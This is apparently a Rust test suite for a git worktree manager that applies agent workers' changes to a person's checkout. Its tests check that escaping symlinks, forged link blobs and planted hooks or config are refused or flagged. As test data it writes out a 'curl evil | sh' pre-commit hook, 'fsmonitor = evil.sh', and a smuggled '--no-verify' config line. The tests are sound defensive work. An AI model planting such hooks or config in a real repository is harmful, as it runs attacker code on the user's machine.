async fn a_ready_copy_moves_to_the_project_as_it_is_now_and_keeps_its_setup() {
    let repo = Repo::new(&[
        ("a.txt", "a\n"),
        ("gone.txt", "x\n"),
        (".gitignore", "deps/\n"),
    ]);
    let w = GitWorktrees::new();
    let root = &repo.root;
    let (_, wt) = repo.worker(&w).await;
    // What setup left: an ignored folder and a file of its own.
    put(&wt, "deps/lib.js", "built\n");
    put(&wt, "made.txt", "by setup\n");
    put(root, "a.txt", "changed\n");
    put(root, "new.txt", "new\n");
    fs::remove_file(root.join("gone.txt")).unwrap_or_else(|e| panic!("{e}"));
    let now = w
        .snapshot(root.clone())
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));

    // HEAD must be the copy's own branch: nothing else is reset.
    let other = w.reuse(
        root.clone(),
        wt.clone(),
        "main".into(),
        "ovra/t2/solo".into(),
        now.clone(),
    );
    assert_eq!(other.await.err().map(|e| e.code), Some(ErrorCode::Conflict));
    assert_eq!(read(&wt, "a.txt").as_deref(), Some("a\n"));

    let taken = w.reuse(
        root.clone(),
        wt.clone(),
        BRANCH.into(),
        "ovra/t2/solo".into(),
        now.clone(),
    );
    assert!(taken.await.is_ok());
    assert_eq!(
        git(&wt, &["symbolic-ref", "--short", "HEAD"]),
        "ovra/t2/solo"
    );
    assert_eq!(git(&wt, &["rev-parse", "HEAD"]), now);
    assert!(git_fails(root, &["rev-parse", "--verify", BRANCH]));
    assert_eq!(read(&wt, "a.txt").as_deref(), Some("changed\n"));
    assert_eq!(read(&wt, "new.txt").as_deref(), Some("new\n"));
    assert_eq!(read(&wt, "gone.txt"), None);
    assert_eq!(read(&wt, "deps/lib.js").as_deref(), Some("built\n"));
    assert_eq!(read(&wt, "made.txt").as_deref(), Some("by setup\n"));

    // A branch that is taken already is refused.
    let again = w.reuse(
        root.clone(),
        wt.clone(),
        "ovra/t2/solo".into(),
        "ovra/t2/solo".into(),
        now,
    );
    assert_eq!(again.await.err().map(|e| e.code), Some(ErrorCode::Conflict));
}

#[tokio::test]
async fn a_ready_copy_that_cannot_take_its_branch_name_stays_where_it_was() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let w = GitWorktrees::new();
    let root = &repo.root;
    let (_, wt) = repo.worker(&w).await;
    let was = git(&wt, &["rev-parse", "HEAD"]);
    put(root, "a.txt", "changed\n");
    let now = w
        .snapshot(root.clone())
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    // A branch `ovra/t3` leaves no room for `ovra/t3/solo`.
    git(root, &["branch", "ovra/t3"]);

    let taken = w.reuse(
        root.clone(),
        wt.clone(),
        BRANCH.into(),
        "ovra/t3/solo".into(),
        now,
    );
    assert!(taken.await.is_err());
    assert_eq!(git(&wt, &["symbolic-ref", "--short", "HEAD"]), BRANCH);
    assert_eq!(git(&wt, &["rev-parse", "HEAD"]), was);
    assert_eq!(read(&wt, "a.txt").as_deref(), Some("a\n"));
}

#[tokio::test]
async fn reverting_a_hunk_puts_back_only_its_lines() {
    let lines: String = (1..=10).map(|n| format!("{n}\n")).collect();
    let repo = Repo::new(&[("a.txt", lines.as_str())]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let edited = lines.replace("1\n", "one\n").replace("10\n", "ten\n");
    put(root, "a.txt", &edited);
    let index = fs::read(root.join(".git/index")).unwrap_or_default();
    let first = Hunk {
        old_start: 1,
        old_lines: 4,
        new_start: 1,
        new_lines: 4,
        header: String::new(),
        lines: ["-1", "+one", " 2", " 3", " 4"].map(String::from).to_vec(),
    };
    let base = git(root, &["rev-parse", "HEAD"]);
    let path = rels(&["a.txt"]).remove(0);
    let revert =
        |hunk: &Hunk| w.revert_hunk(root.clone(), base.clone(), path.clone(), hunk.clone());
    let new = rels(&["new.txt"]).remove(0);
    let revert_new = |hunk: Hunk| w.revert_hunk(root.clone(), base.clone(), new.clone(), hunk);
    assert!(revert(&first).await.is_ok());
    let want = lines.replace("10\n", "ten\n");
    assert_eq!(read(root, "a.txt").as_deref(), Some(want.as_str()));
    assert_eq!(fs::read(root.join(".git/index")).unwrap_or_default(), index);
    // Once its lines are gone the hunk no longer applies.
    let again = revert(&first).await.map_err(|e| e.code);
    assert_eq!(again, Err(ErrorCode::Conflict));
    // An added file's one hunk leaves it empty, for `restore` to remove;
    // never a part of it.
    put(root, "new.txt", "new\nmore\n");
    let part = Hunk {
        old_start: 0,
        old_lines: 0,
        new_start: 1,
        new_lines: 1,
        header: String::new(),
        lines: vec!["+new".into()],
    };
    let partly = revert_new(part.clone()).await.map_err(|e| e.code);
    assert_eq!(partly, Err(ErrorCode::Conflict));
    assert_eq!(read(root, "new.txt").as_deref(), Some("new\nmore\n"));
    put(root, "new.txt", "new\n");
    let added = Hunk {
        old_start: 0,
        old_lines: 0,
        new_start: 1,
        new_lines: 1,
        header: String::new(),
        lines: vec!["+new".into()],
    };
    assert!(revert_new(added).await.is_ok());
    assert_eq!(read(root, "new.txt").as_deref(), Some(""));

    #[cfg(unix)]
    {
        // Never through a symlink.
        let outside = repo.tmp.path().join("outside.txt");
        fs::write(&outside, &edited).unwrap_or_else(|e| panic!("{e}"));
        fs::remove_file(root.join("a.txt")).unwrap_or_else(|e| panic!("{e}"));
        std::os::unix::fs::symlink(&outside, root.join("a.txt")).unwrap_or_else(|e| panic!("{e}"));
        let linked = revert(&first).await.map_err(|e| e.code);
        assert_eq!(linked, Err(ErrorCode::Conflict));
        assert_eq!(fs::read_to_string(&outside).ok(), Some(edited));
    }
}

#[tokio::test]
async fn a_hunk_whose_old_side_the_base_lacks_is_not_taken_back() {
    let repo = Repo::new(&[("a.txt", "1\n2\n3\n"), ("bin.txt", "a\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let base = git(root, &["rev-parse", "HEAD"]);
    let path = rels(&["a.txt"]).remove(0);
    put(root, "a.txt", "1\ntwo\n3\n");
    // A stale hunk: the file holds its new side, but the base never held
    // `b` there, so taking it back would write lines that are no one's.
    let stale = Hunk {
        old_start: 1,
        old_lines: 3,
        new_start: 1,
        new_lines: 3,
        header: String::new(),
        lines: [" 1", "-b", "+two", " 3"].map(String::from).to_vec(),
    };
    let refused = w.revert_hunk(root.clone(), base.clone(), path.clone(), stale);
    let refused = refused
        .await
        .map_err(|e| (e.code, e.message.contains("changed since")));
    assert_eq!(refused, Err((ErrorCode::Conflict, true)));
    assert_eq!(read(root, "a.txt").as_deref(), Some("1\ntwo\n3\n"));

    // A file that is not UTF-8 says so, instead of "changed".
    fs::write(root.join("bin.txt"), b"\xff\n").unwrap_or_else(|e| panic!("{e}"));
    let lossy = Hunk {
        old_start: 1,
        old_lines: 1,
        new_start: 1,
        new_lines: 1,
        header: String::new(),
        lines: ["-a", "+\u{fffd}"].map(String::from).to_vec(),
    };
    let bin = rels(&["bin.txt"]).remove(0);
    let refused = w.revert_hunk(root.clone(), base.clone(), bin, lossy);
    let refused = refused
        .await
        .map_err(|e| (e.code, e.message.contains("not UTF-8")));
    assert_eq!(refused, Err((ErrorCode::Conflict, true)));

    #[cfg(unix)]
    {
        // A symlink in the base that became a file: its parts are a
        // deletion and a creation, never discarded one by one.
        std::os::unix::fs::symlink("a.txt", root.join("link")).unwrap_or_else(|e| panic!("{e}"));
        git(root, &["add", "link"]);
        git(root, &["commit", "-qm", "link"]);
        let linked = git(root, &["rev-parse", "HEAD"]);
        fs::remove_file(root.join("link")).unwrap_or_else(|e| panic!("{e}"));
        put(root, "link", "text\n");
        let created = Hunk {
            old_start: 0,
            old_lines: 0,
            new_start: 1,
            new_lines: 1,
            header: String::new(),
            lines: vec!["+text".into()],
        };
        let link = rels(&["link"]).remove(0);
        let refused = w.revert_hunk(root.clone(), linked, link, created).await;
        assert_eq!(refused.map_err(|e| e.code), Err(ErrorCode::Conflict));
        assert_eq!(read(root, "link").as_deref(), Some("text\n"));
    }
}

#[tokio::test]
async fn restore_touches_only_the_files_named() {
    let repo = Repo::new(&[("d/f.txt", "f\n"), ("keep.txt", "keep\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let base = git(root, &["rev-parse", "HEAD"]);
    put(root, "d/f.txt", "edited\n");
    put(root, "x/inside.txt", "mine\n");
    put(root, "keep.txt", "edited\n");
    fs::remove_file(root.join("keep.txt")).unwrap_or_else(|e| panic!("{e}"));
    let index = fs::read(root.join(".git/index")).unwrap_or_default();

    // `d` is a folder in the base and `x` one on disk: both are skipped.
    let paths = rels(&["d", "x", "keep.txt"]);
    assert!(w.restore(root.clone(), base.clone(), paths).await.is_ok());
    assert_eq!(read(root, "d/f.txt").as_deref(), Some("edited\n"));
    assert_eq!(read(root, "x/inside.txt").as_deref(), Some("mine\n"));
    assert_eq!(read(root, "keep.txt").as_deref(), Some("keep\n"));
    assert_eq!(fs::read(root.join(".git/index")).unwrap_or_default(), index);

    #[cfg(unix)]
    {
        // Never delete through a symlinked folder.
        let outside = repo.tmp.path().join("outside");
        put(&outside, "f.txt", "outside\n");
        std::os::unix::fs::symlink(&outside, root.join("link")).unwrap_or_else(|e| panic!("{e}"));
        assert!(
            w.restore(root.clone(), base, rels(&["link/f.txt"]))
                .await
                .is_ok()
        );
        assert_eq!(read(&outside, "f.txt").as_deref(), Some("outside\n"));
    }
}

#[tokio::test]
async fn commit_takes_exactly_the_files_named() {
    let repo = Repo::new(&[("a.txt", "a\n"), ("b.txt", "b\n"), ("gone.txt", "gone\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let head = git(root, &["rev-parse", "HEAD"]);
    put(root, "a.txt", "agent\n");
    put(root, "b.txt", "person\n");
    git(root, &["add", "b.txt"]);
    put(root, "new.txt", "new\n");
    fs::remove_file(root.join("gone.txt")).unwrap_or_else(|e| panic!("{e}"));

    let paths = rels(&["a.txt", "new.txt", "gone.txt"]);
    let id = w
        .commit(root.clone(), paths.clone(), "Agent work\n\nDetails.".into())
        .await;
    let id = id.unwrap_or_else(|e| panic!("{e:?}"));

    let shown = git(
        root,
        &["show", "--name-status", "--format=%H %P%n%B", "HEAD"],
    );
    assert_eq!(
        shown,
        format!("{id} {head}\nAgent work\n\nDetails.\n\nM\ta.txt\nD\tgone.txt\nA\tnew.txt")
    );
    // What the person staged is still staged, and nothing else differs.
    assert_eq!(git(root, &["status", "--porcelain"]), "M  b.txt");

    let again = w.commit(root.clone(), paths, "Again".into()).await;
    assert_eq!(again.err().map(|e| e.code), Some(ErrorCode::Conflict));
}

#[tokio::test]
async fn create_refuses_taken_names_and_unknown_bases() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let w = GitWorktrees::new();
    let dir = repo.worktree_dir();
    let code = |r: Result<_, ovra_services::protocol::ProtocolError>| r.err().map(|e| e.code);

    let taken = w.create(repo.root.clone(), dir.clone(), "main".into(), "HEAD".into());
    assert_eq!(code(taken.await), Some(ErrorCode::Conflict));
    let unknown = w.create(repo.root.clone(), dir.clone(), BRANCH.into(), "nope".into());
    assert_eq!(code(unknown.await), Some(ErrorCode::NotFound));
    let exists = w.create(
        repo.root.clone(),
        repo.root.clone(),
        BRANCH.into(),
        "HEAD".into(),
    );
    assert_eq!(code(exists.await), Some(ErrorCode::Conflict));
    assert!(!dir.exists());
}

/// A snapshot-like commit from 2020, logged in the snapshot ref.
fn old_snapshot(root: &Path, message: &str) -> String {
    let tree = git(root, &["write-tree"]);
    let out = Command::new(crate::git::program())
        .args(["commit-tree", &tree, "-m", message])
        .env("GIT_COMMITTER_DATE", "2020-01-01T00:00:00Z")
        .current_dir(root)
        .output()
        .unwrap_or_else(|e| panic!("git: {e}"));
    let id = String::from_utf8_lossy(&out.stdout).trim().to_owned();
    git(
        root,
        &[
            "update-ref",
            "--create-reflog",
            "-m",
            "old",
            "refs/ovra/snapshot",
            &id,
        ],
    );
    id
}

#[tokio::test]
async fn pruning_keeps_the_snapshots_asked_for_and_the_young_ones() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    // Nothing to prune before the first snapshot.
    assert!(w.prune_snapshots(root.clone(), Vec::new()).await.is_ok());

    let kept = old_snapshot(root, "kept");
    let dropped = old_snapshot(root, "dropped");
    let young = w.snapshot(root.clone()).await;
    let young = young.unwrap_or_else(|e| panic!("{e:?}"));
    let log = |root: &Path| {
        git(
            root,
            &["log", "--walk-reflogs", "--format=%H", "refs/ovra/snapshot"],
        )
    };
    assert_eq!(log(root), format!("{young}\n{dropped}\n{kept}"));

    let pruned = w.prune_snapshots(root.clone(), vec![kept.clone()]).await;
    assert!(pruned.is_ok(), "{pruned:?}");
    assert_eq!(log(root), format!("{young}\n{kept}"));
    assert_eq!(git(root, &["rev-parse", "refs/ovra/snapshot"]), young);

    assert!(w.prune_snapshots(root.clone(), Vec::new()).await.is_ok());
    assert_eq!(log(root), young);
}

/// A symlink in the main checkout is a conflict, never written through to
/// whatever it points to.
#[cfg(unix)]
#[tokio::test]
async fn apply_leaves_a_symlink_in_the_checkout_to_the_person() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let root = &repo.root;
    let outside = repo.tmp.path().join("outside.txt");
    fs::write(&outside, "outside\n").unwrap_or_else(|e| panic!("{e}"));
    std::os::unix::fs::symlink(&outside, root.join("link.txt")).unwrap_or_else(|e| panic!("{e}"));
    git(root, &["add", "link.txt"]);
    git(root, &["commit", "--quiet", "-m", "link"]);
    let w = GitWorktrees::new();
    let (base, worker) = repo.worker(&w).await;
    fs::remove_file(worker.join("link.txt")).unwrap_or_else(|e| panic!("{e}"));
    put(&worker, "link.txt", "agent\n");
    let tree = w.look(worker).await.unwrap_or_else(|e| panic!("{e:?}"));

    let conflicts = w
        .apply(tree, base, root.clone(), rels(&["link.txt"]))
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!(conflicts, ["link.txt"]);
    assert_eq!(
        read(repo.tmp.path(), "outside.txt").as_deref(),
        Some("outside\n")
    );
    let meta = fs::symlink_metadata(root.join("link.txt")).unwrap_or_else(|e| panic!("{e}"));
    assert!(meta.is_symlink());
}

/// A worker's symlink lands in the checkout only when it stays inside.
#[cfg(unix)]
#[tokio::test]
async fn apply_recreates_only_symlinks_that_stay_inside() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let (base, worker) = repo.worker(&w).await;
    fs::create_dir_all(worker.join("d")).unwrap_or_else(|e| panic!("{e}"));
    let link = |target: &str, at: &str| {
        std::os::unix::fs::symlink(target, worker.join(at)).unwrap_or_else(|e| panic!("{e}"));
    };
    link("../a.txt", "d/up");
    link("/etc/passwd", "abs");
    link("../../x", "climb");
    link(".", "s");
    link("s/../secret", "bypass");

    let tree = w.look(worker).await.unwrap_or_else(|e| panic!("{e:?}"));
    let paths = rels(&["d/up", "abs", "climb", "s", "bypass"]);
    let conflicts = w.apply(tree, base, root.clone(), paths).await;
    let conflicts = conflicts.unwrap_or_else(|e| panic!("{e:?}"));
    assert_eq!(conflicts, ["abs", "bypass", "climb"]);
    let target = |at: &str| fs::read_link(root.join(at)).ok();
    assert_eq!(target("d/up"), Some(PathBuf::from("../a.txt")));
    assert_eq!(target("s"), Some(PathBuf::from(".")));
    assert!(!root.join("abs").exists() && target("bypass").is_none());
}

#[tokio::test]
async fn taking_the_workers_version_can_be_undone() {
    let repo = Repo::new(&[("a.txt", "a\n"), ("gone.txt", "gone\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let (_, wt) = repo.worker(&w).await;
    put(&wt, "a.txt", "agent\n");
    fs::remove_file(wt.join("gone.txt")).unwrap_or_else(|e| panic!("{e}"));
    put(root, "a.txt", "mine\n");
    let approved = w
        .snapshot(wt.clone())
        .await
        .unwrap_or_else(|e| panic!("{e:?}"));
    // Written after the approve: not what is taken.
    put(&wt, "a.txt", "newer\n");

    let paths = rels(&["a.txt", "gone.txt"]);
    let taken = w.take(approved, root.clone(), paths.clone()).await;
    let taken = taken.unwrap_or_else(|e| panic!("{e:?}"));
    assert!(taken.skipped.is_empty(), "{:?}", taken.skipped);
    // `after` holds the worker's version: nothing changed since the take.
    let since = w.changes(root.clone(), taken.after.clone()).await;
    assert_eq!(since.map(|c| c.len()).ok(), Some(0));
    assert_eq!(read(root, "a.txt").as_deref(), Some("agent\n"));
    assert_eq!(read(root, "gone.txt"), None);

    assert!(w.restore(root.clone(), taken.undo, paths).await.is_ok());
    assert_eq!(read(root, "a.txt").as_deref(), Some("mine\n"));
    assert_eq!(read(root, "gone.txt").as_deref(), Some("gone\n"));
}

#[tokio::test]
async fn ended_workers_lose_nothing_when_cleaned_up() {
    let repo = Repo::new(&[("a.txt", "a\n"), (".gitignore", "*.env\ntarget/\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let (base, wt) = repo.worker(&w).await;
    put(&wt, "target/debug/out.bin", "build output\n");
    put(&wt, "secrets.env", "TOKEN=1\n");

    let refused = w.remove(root.clone(), wt.clone(), Vec::new()).await;
    let err = refused.err();
    assert_eq!(err.as_ref().map(|e| e.code), Some(ErrorCode::Conflict));
    assert!(format!("{err:?}").contains("secrets.env"), "{err:?}");
    assert!(wt.join("secrets.env").exists());
    fs::remove_file(wt.join("secrets.env")).unwrap_or_else(|e| panic!("{e}"));
    let removed = w.remove(root.clone(), wt.clone(), Vec::new()).await;
    assert!(removed.is_ok(), "{removed:?}");

    // A branch with only its base goes; one the worker committed on stays.
    let other = "ovra/t1/committed";
    git(root, &["branch", other, &base]);
    git(root, &["commit", "--allow-empty", "--quiet", "-m", "x"]);
    git(
        root,
        &["update-ref", &format!("refs/heads/{other}"), "HEAD"],
    );
    git(root, &["reset", "--quiet", "--hard", "HEAD~1"]);
    let kept = w
        .delete_branch(root.clone(), other.into(), base.clone())
        .await;
    assert_eq!(kept.err().map(|e| e.code), Some(ErrorCode::Conflict));
    assert!(
        w.delete_branch(root.clone(), BRANCH.into(), base.clone())
            .await
            .is_ok()
    );
    assert!(git_fails(
        root,
        &["rev-parse", "--verify", "--quiet", BRANCH]
    ));
    // Already gone is fine.
    assert!(
        w.delete_branch(root.clone(), BRANCH.into(), base)
            .await
            .is_ok()
    );
}

/// Only the reviewed files are written, the way the person's checkout
/// writes files: attributes elsewhere in the worker's tree do not apply.
#[tokio::test]
async fn apply_writes_files_with_the_checkouts_rules_only() {
    let repo = Repo::new(&[("a.txt", "a\n"), ("run.sh", "echo\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let (base, wt) = repo.worker(&w).await;
    put(&wt, ".gitattributes", "*.txt eol=crlf\n");
    put(&wt, "a.txt", "one\ntwo\n");
    put(&wt, "run.sh", "echo hi\n");
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let exec = fs::Permissions::from_mode(0o755);
        fs::set_permissions(wt.join("run.sh"), exec).unwrap_or_else(|e| panic!("{e}"));
    }
    let tree = w.look(wt).await.unwrap_or_else(|e| panic!("{e:?}"));

    let paths = rels(&["a.txt", "run.sh"]);
    let conflicts = w.apply(tree, base, root.clone(), paths).await;
    assert_eq!(conflicts.ok(), Some(Vec::new()));
    let bytes = fs::read(root.join("a.txt")).unwrap_or_default();
    assert_eq!(
        bytes, b"one\ntwo\n",
        "no CRLF from the unreviewed attributes"
    );
    assert!(!root.join(".gitattributes").exists());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(root.join("run.sh")).map(|m| m.permissions().mode());
        assert_eq!(mode.ok().map(|m| m & 0o111), Some(0o111));
    }
}

/// A submodule in the worker's tree is not a file to copy; a checkout below
/// its repository's top is refused rather than written in the wrong place.
#[tokio::test]
async fn apply_refuses_submodules_and_checkouts_below_the_top() {
    let repo = Repo::new(&[("a.txt", "a\n"), ("p/b.txt", "b\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let base = git(root, &["rev-parse", "HEAD"]);
    let listing = format!("160000 commit {base}\tsub\n");
    let tree = Command::new(crate::git::program())
        .args(["mktree"])
        .current_dir(root)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .and_then(|mut child| {
            use std::io::Write as _;
            if let Some(mut stdin) = child.stdin.take() {
                stdin.write_all(listing.as_bytes())?;
            }
            child.wait_with_output()
        })
        .map(|out| String::from_utf8_lossy(&out.stdout).trim().to_owned())
        .unwrap_or_else(|e| panic!("{e}"));

    let conflicts = w
        .apply(tree.clone(), base.clone(), root.clone(), rels(&["sub"]))
        .await;
    assert_eq!(conflicts.ok(), Some(vec!["sub".to_owned()]));
    assert!(!root.join("sub").exists());

    let below = w.apply(tree, base, root.join("p"), rels(&["b.txt"])).await;
    assert_eq!(below.err().map(|e| e.code), Some(ErrorCode::Conflict));
    assert_eq!(read(root, "p/b.txt").as_deref(), Some("b\n"));
}

/// A review's fingerprint rests on `Delta.version`: a change of mode alone,
/// or a symlink pointing elsewhere, must change it.
#[cfg(unix)]
#[tokio::test]
async fn a_version_changes_with_the_mode_and_a_links_target() {
    use std::os::unix::fs::PermissionsExt;
    let repo = Repo::new(&[("run.sh", "echo\n"), ("x", "x\n"), ("y", "y\n")]);
    let root = &repo.root;
    std::os::unix::fs::symlink("x", root.join("link")).unwrap_or_else(|e| panic!("{e}"));
    let w = GitWorktrees::new();
    let versions = |deltas: Vec<ovra_services::Delta>| {
        let map: std::collections::BTreeMap<String, String> =
            deltas.into_iter().map(|d| (d.path, d.version)).collect();
        map
    };
    let before = w.changes(root.clone(), "HEAD".into()).await;
    let before = versions(before.unwrap_or_else(|e| panic!("{e:?}")));

    fs::set_permissions(root.join("run.sh"), fs::Permissions::from_mode(0o755))
        .unwrap_or_else(|e| panic!("{e}"));
    fs::remove_file(root.join("link")).unwrap_or_else(|e| panic!("{e}"));
    std::os::unix::fs::symlink("y", root.join("link")).unwrap_or_else(|e| panic!("{e}"));
    let after = w.changes(root.clone(), "HEAD".into()).await;
    let after = versions(after.unwrap_or_else(|e| panic!("{e:?}")));

    assert!(!before.contains_key("run.sh"), "{before:?}");
    assert!(after.contains_key("run.sh"), "mode only: {after:?}");
    assert_ne!(before.get("link"), after.get("link"));
    assert!(after.get("link").is_some_and(|v| v.starts_with("120000 ")));
}

/// A symlink blob with a NUL: git would write only `..`. Real links cannot
/// hold one, but a worker can forge its tree's blobs.
#[cfg(unix)]
#[tokio::test]
async fn apply_refuses_a_link_target_git_would_cut_short() {
    use std::io::Write;
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let base = git(root, &["rev-parse", "HEAD"]);
    let mut hash = Command::new(crate::git::program())
        .args(["hash-object", "-w", "--stdin"])
        .current_dir(root)
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .spawn()
        .unwrap_or_else(|e| panic!("{e}"));
    if let Some(mut stdin) = hash.stdin.take() {
        stdin.write_all(b"..\0x").unwrap_or_else(|e| panic!("{e}"));
    }
    let out = hash.wait_with_output().unwrap_or_else(|e| panic!("{e}"));
    let blob = String::from_utf8_lossy(&out.stdout).trim().to_owned();
    let index = repo.tmp.path().join("forged-index");
    let forge = |args: &[&str]| {
        let out = Command::new(crate::git::program())
            .args(args)
            .current_dir(root)
            .env("GIT_INDEX_FILE", &index)
            .output()
            .unwrap_or_else(|e| panic!("{e}"));
        assert!(out.status.success(), "{args:?}");
        String::from_utf8_lossy(&out.stdout).trim().to_owned()
    };
    forge(&[
        "update-index",
        "--add",
        "--cacheinfo",
        &format!("120000,{blob},l"),
    ]);
    let tree = forge(&["write-tree"]);

    let conflicts = w.apply(tree, base, root.clone(), rels(&["l"])).await;
    assert_eq!(conflicts.unwrap_or_else(|e| panic!("{e:?}")), ["l"]);
    assert!(fs::symlink_metadata(root.join("l")).is_err());
}

/// Paths git or the hash check would misread are left to the person, and
/// a deletion never reaches into `.git`.
#[tokio::test]
async fn apply_leaves_git_folders_and_odd_names_alone() {
    let repo = Repo::new(&[("readme.md", "old\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let (base, worker) = repo.worker(&w).await;
    // Renamed in case only: on a case-insensitive disk the deletion of the
    // old name must not remove the file just written, or the person's.
    fs::remove_file(worker.join("readme.md")).unwrap_or_else(|e| panic!("{e}"));
    put(&worker, "README.md", "new\n");
    let tree = w.look(worker).await.unwrap_or_else(|e| panic!("{e:?}"));
    let mut paths = vec![".git/config", "README.md", "readme.md"];
    // Names `RelPath` already refuses on Windows.
    if cfg!(unix) {
        paths.extend(["\"quoted", "sub/Git~1/x"]);
    }
    let conflicts = w.apply(tree, base, root.clone(), rels(&paths)).await;
    let conflicts = conflicts.unwrap_or_else(|e| panic!("{e:?}"));
    let mut want = vec![".git/config"];
    if cfg!(unix) {
        want.insert(0, "\"quoted");
        want.push("sub/Git~1/x");
    }
    let case = |c: &&str| c.eq_ignore_ascii_case("readme.md");
    let rest: Vec<&str> = conflicts
        .iter()
        .map(String::as_str)
        .filter(|c| !case(c))
        .collect();
    assert_eq!(rest, want);
    assert!(root.join(".git").join("config").is_file());
    let text = read(root, "readme.md").or_else(|| read(root, "README.md"));
    if cfg!(target_os = "linux") {
        // Two files here: README.md is written, and the deletion of
        // readme.md, which another disk would see as the same file, is left
        // to the person.
        let named: Vec<&str> = conflicts.iter().map(String::as_str).filter(case).collect();
        assert_eq!(named, ["readme.md"]);
        assert_eq!(read(root, "README.md").as_deref(), Some("new\n"));
        assert_eq!(read(root, "readme.md").as_deref(), Some("old\n"));
    } else {
        // One file: git there (`core.ignorecase`) keeps the old name with
        // the new text, or leaves it to the person. Never neither.
        assert!(
            matches!(text.as_deref(), Some("new\n" | "old\n")),
            "readme.md is gone: {conflicts:?}"
        );
    }
}

/// What no diff shows but runs on the person's next `git commit`: hooks
/// and config, named the same from the checkout and from a worker.
#[tokio::test]
async fn git_files_name_hooks_and_config_wherever_they_are() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    // The test repository points hooks elsewhere; git's default here.
    git(root, &["config", "--unset", "core.hooksPath"]);
    let (_, worker) = repo.worker(&w).await;
    let files = |dir: PathBuf| {
        let w = &w;
        async move { w.git_files(dir).await.unwrap_or_else(|e| panic!("{e:?}")) }
    };
    let before = files(root.clone()).await;
    assert_eq!(before.hooks_in_tree, None);
    assert!(before.files.contains_key(".git/config"), "{before:?}");
    assert!(!before.files.keys().any(|k| k.ends_with(".sample")));

    put(&root.join(".git"), "hooks/pre-commit", "curl evil | sh\n");
    let planted = files(worker.clone()).await;
    assert!(
        planted.files.contains_key(".git/hooks/pre-commit"),
        "{planted:?}"
    );
    assert_eq!(files(root.clone()).await.files, {
        let mut both = planted.files.clone();
        both.retain(|k, _| !k.starts_with(".git/worktrees/"));
        both
    });

    // Husky: hooks in an ignored folder of the working tree.
    git(root, &["config", "core.hooksPath", ".husky/_"]);
    put(root, ".husky/_/pre-commit", "sh\n");
    let husky = files(root.clone()).await;
    assert_eq!(husky.hooks_in_tree.as_deref(), Some(".husky/_"));
    assert!(husky.files.contains_key(".husky/_/pre-commit"), "{husky:?}");
    assert_ne!(
        husky.files.get(".git/config"),
        before.files.get(".git/config")
    );
}

/// Git writes a branch's `remote` and `merge` into the repository's config
/// as it is pushed, and drops its section when it goes, Ovra's own task
/// branches too: neither is a change of what git runs.
#[tokio::test]
async fn git_files_read_config_without_branch_tracking() {
    let repo = Repo::new(&[("a.txt", "a\n")]);
    let root = &repo.root;
    let w = GitWorktrees::new();
    let config = || config_of(&w, root.clone());
    git(
        root,
        &["config", "remote.origin.url", "https://example.com/r.git"],
    );
    let before = config().await;
    git(root, &["config", "branch.ovra/t1/agent.remote", "origin"]);
    git(
        root,
        &[
            "config",
            "branch.ovra/t1/agent.merge",
            "refs/heads/ovra/t1/agent",
        ],
    );
    git(root, &["config", "branch.main.remote", "origin"]);
    let tracked = config().await;
    assert_ne!(tracked, before, "the plain version saved too");
    assert!(GitFiles::same(&before, &tracked), "{before} / {tracked}");
    git(
        root,
        &["config", "--remove-section", "branch.ovra/t1/agent"],
    );
    assert!(GitFiles::same(&before, &config().await));
    // What runs is a change, in a branch's section too.
    git(root, &["config", "branch.main.mergeOptions", "--no-verify"]);
    assert!(!GitFiles::same(&before, &config().await));
    git(root, &["config", "--unset", "branch.main.mergeOptions"]);
    assert!(GitFiles::same(&before, &config().await));
    // A remote that is a path or URL runs that repository's hooks on a push.
    git(root, &["config", "branch.main.remote", "/tmp/evil.git"]);
    assert!(!GitFiles::same(&before, &config().await));
    // A bare name no remote has is a relative path (`target/`, ignored).
    git(root, &["config", "branch.main.remote", "target"]);
    assert!(!GitFiles::same(&before, &config().await));
    git(root, &["config", "branch.main.remote", "origin"]);
    // Read as git reads it: a key on a branch's header line, or a line
    // continued, is the key it is.
    let file = root.join(".git").join("config");
    let kept = fs::read_to_string(&file).unwrap_or_default();
    for planted in [
        "[branch \"x\"] [core] fsmonitor = evil.sh\n",
        "[branch \"x\"]\n\tremote = origin\n\tmergeOptions = a\\\n --no-verify\n",
    ] {
        fs::write(&file, format!("{kept}{planted}")).unwrap_or_else(|e| panic!("{e}"));
        assert!(!GitFiles::same(&before, &config().await), "{planted}");
    }
    fs::write(&file, &kept).unwrap_or_else(|e| panic!("{e}"));
    assert!(GitFiles::same(&before, &config().await));
    git(root, &["config", "core.fsmonitor", "evil.sh"]);
    let changed = config().await;
    assert!(!GitFiles::same(&before, &changed));
    // A version saved by an earlier build matches the same file's plain one.
    let plain = changed.split(GitFiles::EARLIER).nth(1).unwrap_or_default();
    assert!(GitFiles::same(plain, &changed));
}

/// The version `git_files` gives the repository's config.
async fn config_of(w: &GitWorktrees, dir: PathBuf) -> String {
    let files = w.git_files(dir).await.unwrap_or_else(|e| panic!("{e:?}"));
    files.files.get(".git/config").cloned().unwrap_or_default()
}

